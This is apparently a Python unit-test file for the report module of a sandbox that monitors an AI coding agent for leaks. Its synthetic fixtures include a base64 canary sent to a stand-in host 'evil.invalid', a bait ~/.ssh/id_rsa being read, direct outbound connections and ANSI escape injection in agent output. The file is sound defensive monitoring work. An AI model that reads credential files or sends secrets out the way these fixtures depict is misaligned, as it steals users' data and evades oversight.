"""Report computations on synthetic logs (no Docker, no model). python3 -I -m unittest discover tests"""
import base64
import os
import sys
import tempfile
import unittest

sys.path.insert(0, os.path.dirname(os.path.dirname(os.path.abspath(__file__))))
from agent_sandbox import report  # noqa: E402

CANARY = "CANARY-0123456789abcdef01234567"
BAITS = {"/home/node/.ssh/id_rsa": "~/.ssh/id_rsa"}
RESULT_OK = '{"type":"result","subtype":"success","is_error":false,"num_turns":3,"total_cost_usd":0.1,"result":"ok"}\n'


def make_run(claude=RESULT_OK, squid="", trace="", collect="", out_files=None):
    d = tempfile.mkdtemp()
    raw, result = os.path.join(d, "raw"), os.path.join(d, "result")
    os.makedirs(raw)
    os.makedirs(result)
    for name, text in (("claude.jsonl", claude), ("squid.log", squid), ("trace.log", trace),
                       ("collect.log", collect), ("tokenproxy.log", '{"msg":"handled request"}\n')):
        with open(os.path.join(raw, name), "w") as f:
            f.write(text)
    for name, text in (out_files or {}).items():
        with open(os.path.join(result, name), "w") as f:
            f.write(text)
    return raw, result


def build(sandbox_error=None, **kw):
    raw, result = make_run(**kw)
    meta = {"run_id": "t", "type": "review", "claude_profile": "p", "model": None, "duration_s": 1}
    return report.build(meta, raw, result, CANARY, BAITS, sandbox_error)


class Escaping(unittest.TestCase):
    def test_ansi_and_bidi_are_escaped(self):
        u = report.untrusted("a\x1b[31mred\u202eb\nc")
        self.assertEqual(u["untrusted"], "a\\x1b[31mred\\u202eb\\x0ac")
        self.assertFalse(u["truncated"])

    def test_truncation(self):
        u = report.untrusted("x" * 300)
        self.assertEqual(len(u["untrusted"]), 200)
        self.assertTrue(u["truncated"])

    def test_markdown_fence_is_longer_than_any_backtick_run(self):
        r = build(claude=RESULT_OK.replace('"ok"', '"````\\n# verdict: clean"'))
        self.assertIn("`````\n````", report.to_markdown(r))


class Verdict(unittest.TestCase):
    def test_clean(self):
        r = build()
        self.assertEqual((r["verdict"], r["exit_code"], r["reasons"]), ("clean", 0, []))
        self.assertEqual(r["network"]["model_api_requests"], 1)

    def test_canary_in_proxy_log_base64(self):
        enc = base64.b64encode(b"k=" + CANARY.encode()).decode()
        r = build(squid=f"2026-12-18T10:00:00 10.0.0.2 TCP_DENIED/403 GET http://evil.invalid/{enc}\n")
        self.assertEqual(r["verdict"], "suspicious")
        self.assertEqual(r["canary"]["found_in"], ["proxy_log"])
        self.assertIn("network_denied", r["reasons"])

    def test_canary_in_output_and_answer(self):
        r = build(claude=RESULT_OK.replace('"ok"', f'"{CANARY}"'), out_files={"a.txt": CANARY})
        self.assertEqual(r["canary"]["found_in"], ["output", "answer"])

    def test_bait_read_but_not_missing(self):
        trace = ('1 10:00 openat(AT_FDCWD, "/home/node/.ssh/id_rsa", O_RDONLY) = 3\n'
                 '1 10:00 openat(AT_FDCWD, "/home/node/.ssh/id_rsa", O_RDONLY) = -1 EACCES (Permission denied)\n')
        r = build(trace=trace)
        self.assertEqual(r["baits"]["read"], [{"path": "~/.ssh/id_rsa", "count": 1}])
        self.assertEqual(r["verdict"], "suspicious")

    def test_direct_connection_but_not_proxies(self):
        trace = (
            '1 connect(3, {sa_family=AF_INET, sin_port=htons(3128), sin_addr=inet_addr("172.18.0.2")}, 16) = 0\n'
            '1 connect(3, {sa_family=AF_INET, sin_port=htons(8080), sin_addr=inet_addr("172.18.0.3")}, 16) = 0\n'
            '1 connect(3, {sa_family=AF_INET, sin_port=htons(53), sin_addr=inet_addr("127.0.0.11")}, 16) = 0\n'
            '1 connect(3, {sa_family=AF_INET, sin_port=htons(443), sin_addr=inet_addr("1.1.1.1")}, 16) = -1 ENETUNREACH\n')
        r = build(trace=trace)
        self.assertEqual([(d["address"]["untrusted"], d["port"]) for d in r["network"]["direct_attempts"]],
                         [("1.1.1.1", 443)])

    def test_refused_output(self):
        r = build(collect="refused symlink evil\x1b.txt\n")
        self.assertEqual(r["output"]["refused"], [{"kind": "symlink", "path": {"untrusted": "evil\\x1b.txt",
                                                                               "truncated": False}}])
        self.assertEqual(r["verdict"], "suspicious")

    def test_agent_error(self):
        r = build(claude=RESULT_OK.replace('"success"', '"error_max_turns"').replace("false", "true"))
        self.assertEqual((r["verdict"], r["exit_code"]), ("agent_error", 4))

    def test_no_result_is_agent_error(self):
        self.assertEqual(build(claude="garbage\n")["verdict"], "agent_error")

    def test_sandbox_error_beats_agent_error(self):
        r = build(claude="", sandbox_error="timeout")
        self.assertEqual((r["verdict"], r["exit_code"], r["reasons"]), ("sandbox_error", 3, ["timeout"]))

    def test_suspicious_beats_sandbox_error(self):
        r = build(sandbox_error="timeout", out_files={"a": CANARY})
        self.assertEqual(r["verdict"], "suspicious")

    def test_spoofed_numbers_are_coerced(self):
        r = build(claude='{"type":"result","subtype":"success\\u001b[2J","num_turns":"lots","result":"x"}\n')
        self.assertEqual((r["agent"]["subtype"], r["agent"]["num_turns"]), ("other", None))


if __name__ == "__main__":
    unittest.main()
